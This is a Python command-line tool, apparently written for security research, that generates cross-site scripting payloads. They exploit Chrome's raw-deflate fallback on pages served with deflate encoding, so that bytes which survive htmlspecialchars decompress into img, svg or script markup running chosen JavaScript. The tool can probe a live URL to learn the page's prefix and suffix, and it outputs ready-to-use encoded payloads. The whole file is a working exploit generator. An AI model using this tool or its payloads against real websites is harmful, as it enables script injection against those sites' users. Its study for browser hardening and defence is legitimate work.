#!/usr/bin/env python3
"""Raw-deflate XSS payload generator for pages that reflect input AFTER a fixed prefix (e.g. through PHP
htmlspecialchars) and are served with `Content-Encoding: deflate`.

Why it can work
  Chrome (net/filter/gzip_source_stream.cc) first tries the zlib format; if the body's first two bytes are not
  a zlib header it prepends a dummy `78 01` and decodes the body as RAW deflate. The page's fixed prefix is
  therefore itself deflate data. If it starts a fixed-Huffman block (e.g. '{' = BFINAL=1, BTYPE=01) and its
  last, unfinished token can be completed validly, the reflected bytes continue that block. Chrome never
  checks the adler32 when the stream is cut off, so the page's fixed suffix only has to decode without error.

Constraints and how they are met
  * Payload bytes must pass htmlspecialchars unchanged: 0x00-0x7F except < > " ' & (valid 1-byte UTF-8).
  * In a run of consecutive 8-bit literal codes, bit 7 of every payload byte comes from the same bit of each
    code, so whole words like "<svg" or "</script" can't be written at any alignment.
  * The alignment can be shifted by 9-bit literals (bytes 0xA0-0xFF in the OUTPUT), which are harmless:
      - as free text before/after the markup,
      - as junk attribute names inside a tag:   <IMG ¥¤ src=x ...>
      - inside JS comments:                     alert/*¥*/(1)
  * Equivalent spellings widen the search: tag/attribute case, separators (space, tab, LF, FF, '/'),
    several vectors (img/svg/body/details/input/iframe/video), \\uXXXX escapes in JS identifiers, alert`1`.
  An exhaustive breadth-first search over (template piece, alternative, position, zone state, pending bits)
  finds the shortest payload; it is then padded and verified exactly like Chrome: zlib(78 01 + whole body).

Usage
  deflate_xss.py --probe 'http://host/page.php?x={X}'            learns the fixed prefix/suffix via a marker
  deflate_xss.py --prefix '{"data":"' --suffix '"}\\n'           python-escaped strings
  options: --js 'alert(1)'  --format url|hex|raw  --allow-hex HEX  --seed N
"""
import argparse, codecs, random, sys, urllib.parse, urllib.request, zlib
from collections import deque

# ---------------------------------------------------------------- fixed Huffman (RFC 1951 3.2.6)
def lit_code(sym):
    if sym < 144: return 0x30 + sym, 8
    if sym < 256: return 0x190 + sym - 144, 9
    if sym < 280: return sym - 256, 7
    return 0xC0 + sym - 280, 8
LEN_BASE = [3, 4, 5, 6, 7, 8, 9, 10, 11, 13, 15, 17, 19, 23, 27, 31, 35, 43, 51, 59, 67, 83, 99, 115, 131, 163, 195, 227, 258]
LEN_EXTRA = [0] * 8 + [1] * 4 + [2] * 4 + [3] * 4 + [4] * 4 + [5] * 4 + [0]
DIST_BASE = [1, 2, 3, 4, 5, 7, 9, 13, 17, 25, 33, 49, 65, 97, 129, 193, 257, 385, 513, 769, 1025, 1537, 2049, 3073,
             4097, 6145, 8193, 12289, 16385, 24577]
DIST_EXTRA = [0, 0, 0, 0, 1, 1, 2, 2, 3, 3, 4, 4, 5, 5, 6, 6, 7, 7, 8, 8, 9, 9, 10, 10, 11, 11, 12, 12, 13, 13]
def code_bits(code, n): return tuple((code >> (n - 1 - i)) & 1 for i in range(n))     # Huffman codes: MSB first
def extra_bits(v, n): return tuple((v >> i) & 1 for i in range(n))                    # extra bits: LSB first
LIT = {c: code_bits(*lit_code(c)) for c in range(256)}

# ---------------------------------------------------------------- decoding the fixed prefix
class Need(Exception): pass
def read_token(bits, pos, history):
    def take(n):
        nonlocal pos
        if pos + n > len(bits): raise Need
        v = bits[pos:pos + n]; pos += n; return v
    c = 0
    for b in take(7): c = (c << 1) | b
    if c <= 23: sym = 256 + c
    else:
        c = (c << 1) | take(1)[0]
        if 0x30 <= c <= 0xBF: sym = c - 0x30
        elif 0xC0 <= c <= 0xC7: sym = 280 + c - 0xC0
        else: c = (c << 1) | take(1)[0]; sym = 144 + c - 0x190
    if sym < 256: return pos, bytes([sym])
    if sym == 256: raise ValueError("end of block")
    if sym > 285: raise ValueError("invalid length symbol")
    li = sym - 257
    length = LEN_BASE[li] + sum(b << i for i, b in enumerate(take(LEN_EXTRA[li])))
    di = 0
    for b in take(5): di = (di << 1) | b
    if di > 29: raise ValueError("invalid distance symbol")
    dist = DIST_BASE[di] + sum(b << i for i, b in enumerate(take(DIST_EXTRA[di])))
    if dist > len(history): raise ValueError(f"distance {dist} too far back ({len(history)} bytes output)")
    out = bytearray(history)
    for _ in range(length): out.append(out[-dist])
    return pos, bytes(out[len(history):])

def decode_prefix(prefix):
    bits = tuple((b >> i) & 1 for b in prefix for i in range(8))
    final, btype = bits[0], bits[1] | (bits[2] << 1)
    if btype != 1:
        sys.exit(f"the page's first byte starts a deflate block of type {btype}; only fixed-Huffman (type 1) is supported")
    pos, out = 3, b""
    while True:
        try:
            npos, o = read_token(bits, pos, out)
        except Need:
            return out, bits[pos:], final
        except ValueError as e:
            sys.exit(f"not exploitable: the fixed prefix itself fails as deflate ({e}) at bit {pos}")
        pos, out = npos, out + o

def completions(leftover, history, max_extra=22):
    if not leftover: return [((), b"")]
    res = []
    def grow(extra):
        try:
            pos, out = read_token(leftover + extra, 0, history)
            if pos == len(leftover) + len(extra): res.append((extra, out))
        except Need:
            if len(extra) < max_extra: grow(extra + (0,)); grow(extra + (1,))
        except ValueError:
            pass
    grow(())
    return res

# ---------------------------------------------------------------- templates
WS = [b" ", b"\t", b"\n", b"\x0c"]
SEP = WS + [b"/"]
JUNK = [bytes([c]) for c in range(0xA0, 0x100)]          # 9-bit literals: shift alignment by one bit
FREE8 = [bytes([c]) for c in b"abcdefghijklmnopqrstuvwxyz0123456789 "]
# JS whitespace / line terminators outside ASCII (page is UTF-8): 2-3 nine-bit literals each
MBWS = [b"\xc2\xa0", b"\xe2\x80\xa8", b"\xe2\x80\xa9", b"\xe3\x80\x80", b"\xef\xbb\xbf", b"\xe1\x9a\x80"] + \
       [b"\xe2\x80" + bytes([c]) for c in range(0x80, 0x8b)] + [b"\xe2\x80\xaf", b"\xe2\x81\x9f"]
LINE_CONT = [b"\\\n", b"\\\xe2\x80\xa8", b"\\\xe2\x80\xa9"]  # template-literal line continuations (cooked to "")

def ci(word):
    if isinstance(word, str): word = word.encode()
    return [("alts", sorted({bytes([c]).lower(), bytes([c]).upper()})) for c in word]

def js_call(js, attr):
    """call in an unquoted attribute (attr=True: no ASCII whitespace) or in a <script> body."""
    jz = ("zone", "JA" if attr else "JS")
    if js.endswith(")") and "(" in js and js[:js.index("(")].isidentifier():
        name, arg = js[:js.index("(")].encode(), js[js.index("(") + 1:-1].encode()
        ident = [("alts", [bytes([c]), b"\\u%04x" % c, b"\\u{%x}" % c]) for c in name]
        argp = [("alts", [bytes([c])]) for c in arg]
        paren = [("alts", [b"("]), jz] + argp + [jz, ("alts", [b")"])]
        tmpl = [("alts", [b"`"]), ("zone", "TL")] + argp + [("zone", "TL"), ("alts", [b"`"])]
        return [jz] + ident + [jz, ("choice", [paren, tmpl])]
    return [("alts", [bytes([c])]) for c in js.encode()]

def tag(name, attrs, event, call):
    g = [("zone", "F"), ("alts", [b"<"])] + ci(name)
    for a, v in attrs:
        g += [("alts", SEP), ("zone", "G")] + ci(a)
        if v is not None: g += [("zone", "W"), ("alts", [b"="]), ("zone", "W")] + v
    return g + [("alts", SEP), ("zone", "G")] + ci(event) + [("zone", "W"), ("alts", [b"="]), ("zone", "W")] \
             + call + [("zone", "E"), ("alts", [b">"]), ("zone", "T")]

def flatten(grammar):
    """Expand ('choice', [g1, g2]) into separate grammars."""
    out = [[]]
    for piece in grammar:
        if piece[0] == "choice":
            out = [o + list(alt) for o in out for alt in piece[1]]
        else:
            out = [o + [piece] for o in out]
    return out

def templates(js):
    ca, cs = js_call(js, True), js_call(js, False)
    x = [("alts", [bytes([c]) for c in b"xXyYzZ0123456789"])]
    raw = [
        ("img src onerror", tag("img", [("src", None)], "onerror", ca)),
        ("img src=x onerror", tag("img", [("src", x)], "onerror", ca)),
        ("svg onload", tag("svg", [], "onload", ca)),
        ("body onload", tag("body", [], "onload", ca)),
        ("details open ontoggle", tag("details", [("open", None)], "ontoggle", ca)),
        ("script", [("zone", "F"), ("alts", [b"<"])] + ci("script") + [("zone", "W"), ("alts", [b">"])] + cs
                   + [("zone", "JS"), ("alts", [b"<"]), ("alts", [b"/"])] + ci("script") + [("zone", "W"), ("alts", [b">"]), ("zone", "T")]),
    ]
    return [(n, g) for n, gr in raw for g in flatten(gr)]

def dictionary_chunks(js):
    """Strings worth having in the copy dictionary (all substrings of a few canonical spellings)."""
    words = [b"<img src onerror=", b"onerror=", b"onload=", b"ontoggle=", b"<svg", b"<body", b"<details open",
             b"<script>", b"</script>", js.encode(), b"`1`", b"(1)", b"r=" + js.encode()[:3]]
    chunks = set()
    for w in words:
        for L in range(3, 9):
            for i in range(len(w) - L + 1):
                chunks.add(w[i:i + L])
    return chunks

# ---------------------------------------------------------------- search
def make_step(allowed):
    def step(partial, tbits):
        bits = partial + tbits
        n = len(bits) // 8
        for k in range(n):
            if sum(bits[k * 8 + i] << i for i in range(8)) not in allowed: return None
        return bits[n * 8:]
    return step

def zone_moves(zone, sub):
    """-> (list of (token bytes, new_sub), may_exit). Zones:
       F/T free text, W ASCII ws, G tag gap (must end on ws), E end-of-tag gap,
       JA JS gap inside an unquoted attribute (non-ASCII ws, comments), JS JS gap in <script>, TL template gap."""
    if zone in "FT": return [(c, 0) for c in FREE8 + JUNK], True
    if zone == "W":  return [(c, 0) for c in WS], True
    if zone == "G":  return [(c, 0) for c in WS] + [(c, 1) for c in JUNK], sub == 0
    if zone == "E":  return [(c, 1) for c in WS] + ([(c, 2) for c in JUNK] if sub else []), True
    if zone == "TL": return [(c, 0) for c in LINE_CONT], True
    if zone in ("JA", "JS"):                      # 0 code, 1 after '/', 2 in comment, 3 after '*' in comment
        ascii_ws = WS if zone == "JS" else []
        if sub == 0: return [(c, 0) for c in ascii_ws + MBWS] + [(b"/", 1)], True
        if sub == 1: return [(b"*", 2)], False
        inner = JUNK + FREE8 + MBWS
        if sub == 2: return [(c, 2) for c in inner] + [(b"*", 3)], False
        return [(b"/", 0), (b"*", 3)] + [(c, 2) for c in inner], False
    raise ValueError(zone)

def tok_bits(bs):
    return tuple(b for c in bs for b in LIT[c])

def consume(grammar, g, data):
    """Advance grammar position g=(gi, ai, ri, sub) over the literal bytes `data` (for copy tokens).
    Returns the set of reachable positions (zones may be entered/exited; only 1-byte zone tokens)."""
    cur = {g}
    for byte in data:
        b = bytes([byte]); nxt = set()
        frontier, seen = list(cur), set(cur)
        while frontier:                                   # epsilon: exit zones
            gi, ai, ri, sub = frontier.pop()
            if gi < len(grammar) and grammar[gi][0] == "zone":
                _, can_exit = zone_moves(grammar[gi][1], sub)
                if can_exit:
                    e = (gi + 1, 0, 0, 0)
                    if e not in seen: seen.add(e); frontier.append(e)
        for gi, ai, ri, sub in seen:
            if gi >= len(grammar): continue
            kind, d = grammar[gi]
            if kind == "alts":
                for a in (range(len(d)) if ri == 0 else [ai]):
                    alt = d[a]
                    if alt[ri:ri + 1] == b:
                        nxt.add((gi + 1, 0, 0, 0) if ri + 1 == len(alt) else (gi, a, ri + 1, 0))
            else:
                toks, _ = zone_moves(d, sub)
                for t, nsub in toks:
                    if t == b: nxt.add((gi, 0, 0, nsub))
        cur = nxt
        if not cur: break
    return cur

def search(grammar, starts, step, dict_text, max_states=1_500_000):
    """BFS; state = (gi, ai, ri, sub, mlen, partial). mlen = bytes output since the dictionary (for copy distances).
    Yields bit tuples (after the dictionary), shortest first."""
    q, parent = deque(), {}
    for partial in starts:
        st = (0, 0, 0, 0, 0, partial)
        if st not in parent: parent[st] = (None, ()); q.append(st)
    # copy candidates: substrings of the dictionary text (fixed), indexed by their first byte
    occ = {}
    for L in range(3, 13):
        for i in range(len(dict_text) - L + 1):
            occ.setdefault(dict_text[i:i + L], []).append(i)
    def path(st):
        chunks = []
        while st is not None:
            prev, tb = parent[st]; chunks.append(tb); st = prev
        return tuple(b for c in reversed(chunks) for b in c)
    while q and len(parent) < max_states:
        st = q.popleft()
        gi, ai, ri, sub, mlen, partial = st
        if gi == len(grammar):
            yield path(st); continue
        kind, data = grammar[gi]
        moves = []
        if kind == "alts":
            for a in (range(len(data)) if ri == 0 else [ai]):
                alt = data[a]
                nxt = (gi + 1, 0, 0, 0) if ri + 1 == len(alt) else (gi, a, ri + 1, 0)
                moves.append((nxt, LIT[alt[ri]], 1))
        else:
            toks, can_exit = zone_moves(data, sub)
            if can_exit: moves.append(((gi + 1, 0, 0, 0), (), 0))
            for t, nsub in toks:
                moves.append(((gi, 0, 0, nsub), tok_bits(t), len(t)))
        # copy tokens from the dictionary (only where the grammar accepts the copied bytes)
        if mlen < 2000:
            for text, idxs in occ.items():
                ends = consume(grammar, (gi, ai, ri, sub), text)
                if not ends: continue
                for i in idxs[-3:]:
                    dist = mlen + len(dict_text) - i
                    if dist > 32768: continue
                    cb = copy_bits(len(text), dist)
                    for e in ends: moves.append((e, cb, len(text)))
        for nxt, tb, olen in moves:
            np_ = step(partial, tb)
            if np_ is None: continue
            ns = nxt + (mlen + olen, np_)
            if ns in parent: continue
            parent[ns] = (st, tb); q.append(ns)

def copy_bits(length, dist):
    li = max(i for i in range(29) if LEN_BASE[i] <= length)
    if li == 28 and length != 258: li = 27
    di = max(i for i in range(30) if DIST_BASE[i] <= dist)
    return code_bits(*lit_code(257 + li)) + extra_bits(length - LEN_BASE[li], LEN_EXTRA[li]) \
         + code_bits(di, 5) + extra_bits(dist - DIST_BASE[di], DIST_EXTRA[di])

def build_dictionary(partial, chunks, step, rnd):
    """Write as many chunks as possible into free text (junk between them). Returns (bits, text, partial)."""
    bits, text = (), b""
    for ch in sorted(chunks, key=lambda c: (-len(c), rnd.random())):
        if ch in text or b"&" in ch: continue
        r = bfs_chunk(partial, ch, step)
        if r is None: continue
        tb, o, partial = r
        bits += tb; text += o
    return bits, text, partial

def bfs_chunk(start_partial, chunk, step, max_states=60000):
    """free-text filler* + chunk (literals). Returns (bits, output, partial) or None."""
    q, parent = deque(), {}
    st0 = (0, start_partial); parent[st0] = None; q.append(st0)
    while q and len(parent) < max_states:
        st = q.popleft(); i, partial = st
        if i == len(chunk) + 1:
            out, bits, s = [], [], st
            while parent[s] is not None:
                prev, tb, o = parent[s]; bits.append(tb); out.append(o); s = prev
            return tuple(b for t in reversed(bits) for b in t), b"".join(reversed(out)), partial
        moves = [(0, LIT[c[0]], c) for c in FREE8 + JUNK] + [(1, (), b"")] if i == 0 else [(i + 1, LIT[chunk[i - 1]], chunk[i - 1:i])]
        for ni, tb, o in moves:
            np_ = step(partial, tb)
            if np_ is None: continue
            ns = (ni, np_)
            if ns in parent: continue
            parent[ns] = (st, tb, o); q.append(ns)
    return None

def finish(prefix, bits, suffix, allowed):
    pad = (-len(bits)) % 8
    for fill in range(1 << pad):
        t = bits + extra_bits(fill, pad)
        payload = bytes(sum(t[k * 8 + i] << i for i in range(8)) for k in range(len(t) // 8))
        if any(b not in allowed for b in payload): continue
        try:
            out = zlib.decompressobj(15).decompress(b"\x78\x01" + prefix + payload + suffix)   # Chrome's fallback
        except zlib.error:
            continue
        return payload, out
    return None

def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--prefix"); ap.add_argument("--suffix", default="")
    ap.add_argument("--probe", help="URL containing {X}; learns prefix/suffix by reflecting a marker")
    ap.add_argument("--js", default="alert(1)")
    ap.add_argument("--seed", type=int, default=0)
    ap.add_argument("--allow-hex", help="allowed payload bytes (default 0x00-0x7F minus < > \" ' &)")
    ap.add_argument("--format", choices=["url", "hex", "raw"], default="url")
    a = ap.parse_args()
    if a.probe:
        marker = "Zq9xMARKERx9qZ"
        body = urllib.request.urlopen(a.probe.replace("{X}", marker)).read()
        prefix, found, suffix = body.partition(marker.encode())
        if not found: sys.exit("marker not reflected")
    else:
        unesc = lambda s: codecs.decode(s, "unicode_escape").encode("latin-1")
        prefix, suffix = unesc(a.prefix), unesc(a.suffix)
    allowed = set(bytes.fromhex(a.allow_hex)) if a.allow_hex else {b for b in range(0x80) if b not in b"<>\"'&"}
    if len(prefix) >= 2 and prefix[0] & 15 == 8 and ((prefix[0] << 8) | prefix[1]) % 31 == 0:
        sys.exit("the prefix is a valid zlib header, so Chrome won't fall back to raw deflate")
    hist0, leftover, final = decode_prefix(prefix)
    step = make_step(allowed)
    starts = [(e, o, p) for e, o in completions(leftover, hist0) if b"<" not in o and b"&" not in o
              for p in [step((), e)] if p is not None]
    sys.stderr.write(f"prefix {prefix!r}: fixed-Huffman block (BFINAL={final}), decodes to {len(hist0)} bytes, "
                     f"unfinished token = {len(leftover)} bits, {len(starts)} usable completions\n")
    if not starts: sys.exit("not exploitable: the prefix's unfinished token has no valid completion")
    rnd = random.Random(a.seed)
    tried = 0
    for extra, out0, partial0 in sorted(starts, key=lambda _: rnd.random())[:6]:
        dbits, dtext, partial = build_dictionary(partial0, dictionary_chunks(a.js), step, rnd)
        dict_text = hist0 + out0 + dtext
        if b"<" in dtext.replace(b"<img", b"").replace(b"<svg", b"").replace(b"<body", b"").replace(b"<script", b"").replace(b"<details", b"").replace(b"</script", b""):
            pass
        sys.stderr.write(f"dictionary: {len(dtext)} bytes of free text with {sum(1 for c in dictionary_chunks(a.js) if c in dtext)} chunks\n")
        # the dictionary itself must not open a tag that swallows the payload: neutralise with a trailing '>' if needed
        for name, grammar in templates(a.js):
            n = 0
            for bits in search(grammar, [partial], step, dict_text):
                n += 1
                if n > 60: break
                f = finish(prefix, tuple(extra) + dbits + bits, suffix, allowed)
                if not f: continue
                payload, decoded = f
                sys.stderr.write(f"found with template '{name}': {len(payload)} payload bytes\n"
                                 f"Chrome-style decode of the whole body: {decoded!r}\n")
                outp = {"url": lambda: urllib.parse.quote(payload, safe="").encode(), "hex": lambda: payload.hex().encode(),
                        "raw": lambda: payload}[a.format]()
                sys.stdout.buffer.write(outp + (b"" if a.format == "raw" else b"\n"))
                return
            tried += 1
        sys.stderr.write(f"no template worked with this completion ({tried} grammars tried)\n")
    sys.exit("no payload found")

if __name__ == "__main__":
    main()
